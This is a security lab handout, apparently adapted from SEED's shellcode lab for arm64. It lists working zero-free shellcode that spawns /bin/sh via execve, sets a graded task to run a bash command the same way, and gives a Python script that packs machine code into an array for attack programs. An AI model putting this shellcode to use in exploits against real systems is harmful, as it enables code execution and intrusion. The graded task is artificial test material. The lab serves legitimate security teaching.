The second approach builds the shell string and the `argv[]` array on the stack while the code runs, and gets their addresses from the stack pointer. SEED's sample shellcode for it is `~/lab/another_sh64.s`. Its comments explain it briefly; the SEED book explains it in much more detail.

```
.section .text
.global _start

_start:
    // Let x8 = 0x68732f2f6e69622f, which is "/bin//sh"
    movz x8, 0x622f
    movk x8, 0x6e69, lsl 16
    movk x8, 0x2f2f, lsl 32
    movk x8, 0x6873, lsl 48

    stp  x8, xzr, [sp, -16]!  // push 0 and x8 into stack
    //mov  x0, sp             // This one has a zero in the machine code
    adds x9, sp, 88           // x9 = sp + 88
    mov  x8, 88               // x8 = 88
    sub  x0, x9, x8           // x0 = x9 - x8 = sp

    stp  x0, xzr, [sp, -16]!  // push argv[0] and argv[1] into stack

    //mov  x1, sp             // This one has a zero in the machine code
    adds x9, sp, 88           // x9 = sp + 88
    mov  x8, 88               // x8 = 88
    sub  x1, x9, x8           // x1 = x9 - x8 = sp

    mov  x2, xzr              // x2 = 0
    mov  x8, 221              // x8 = 221: execve's system call number
    svc  0x1337               // Invoke execve()
```

> **Differs from SEED:** SEED's printed listing is the amd64 one. This is SEED's arm64 file, `~/lab/another_sh64.s`, with the same job: it starts `/bin/sh`.

Build it into a 64-bit program with these commands:

```
// For arm64
$ as another_sh64.s -o another_sh64.o
$ ld another_sh64.o -o another_sh64
```

> **Note:** `make another_sh64` runs the two commands above.

> **Differs from SEED:** SEED's text names the files `mysh_64.s`, `mysh_64.o` and `mysh_64` here, and gives the amd64 commands (`nasm`) first. Here the file is called `another_sh64.s`.

### Task 3.a

The sample runs `"/bin/sh"`. Change it to run this more complicated shell command, building its strings and its `argv[]` array on the stack:

```
/bin/bash -c "echo hello; ls -la"
```

Then look at its machine code with `objdump -d`, and make sure that there is no zero in it.

> **Note:** Write your answer in `~/lab/another_sh64.s`, as you did for `mysh64.s`; keep a copy of the original if you want it.

### Task 3.b

> **Questions:** Compare the two approaches of this lab. How does each one find the addresses of its data, and what does it take to keep zeros out of each? Which one do you like better, and why?

### Appendix: Using the shellcode in attacking code

A real attack carries the shellcode in its attack code, such as a Python or C program, usually in an array. Turning the machine code into an array by hand is tedious, especially if you do it many times. SEED's `~/lab/convert.py` does it for you. Copy the shellcode part of the `xxd` output, and paste it into the program between the lines marked `"""`:

```python
#!/usr/bin/env python3

# Run "xxd -p -c 20 rev_sh.o",
# copy and paste the machine code to the following:
ori_sh ="""
copy and paste machie code here
"""

sh = ori_sh.replace("\n", "")

length  = int(len(sh)/2)
print("Length of the shellcode: {}".format(length))
s = 'shellcode= (\n' + '   "'
for i in range(length):
    s += "\\x" + sh[2*i] + sh[2*i+1]
    if i > 0 and i % 16 == 15:
       s += '"\n' + '   "'
s += '"\n' + ").encode('latin-1')"
print(s)
```

`convert.py` then prints Python code like this, which you can put in your attack code. It stores the shellcode in a Python array.

```
$ ./convert.py
Length of the shellcode: 8
shellcode= (
   "\x20\x00\x80\xd2\x01\x00\x00\x10"
).encode('latin-1')
```

> **Note:** The lines `copy and paste machie code here` and `rev_sh.o` are as SEED's file has them: they are SEED's placeholders. Use the name of your own object file. The appendix is not a task, and nothing in it is checked.

> **Differs from SEED:** SEED's sample output shows 35 bytes of 32-bit x86 machine code. The output above is for the first two instruction words of `hello.o` only, to show the format.

> **Check:** the Check builds `~/lab/another_sh64.s` itself, with `as` and `ld --omagic` (which does not change a program that does not write to its code), and runs the program in a new folder that holds one file with a random name. It passes when the program has no zero byte in `.text` and nothing in any other section, and prints `hello` and a long directory listing that shows that file. Leave your file in `~/lab` as it is while it runs.
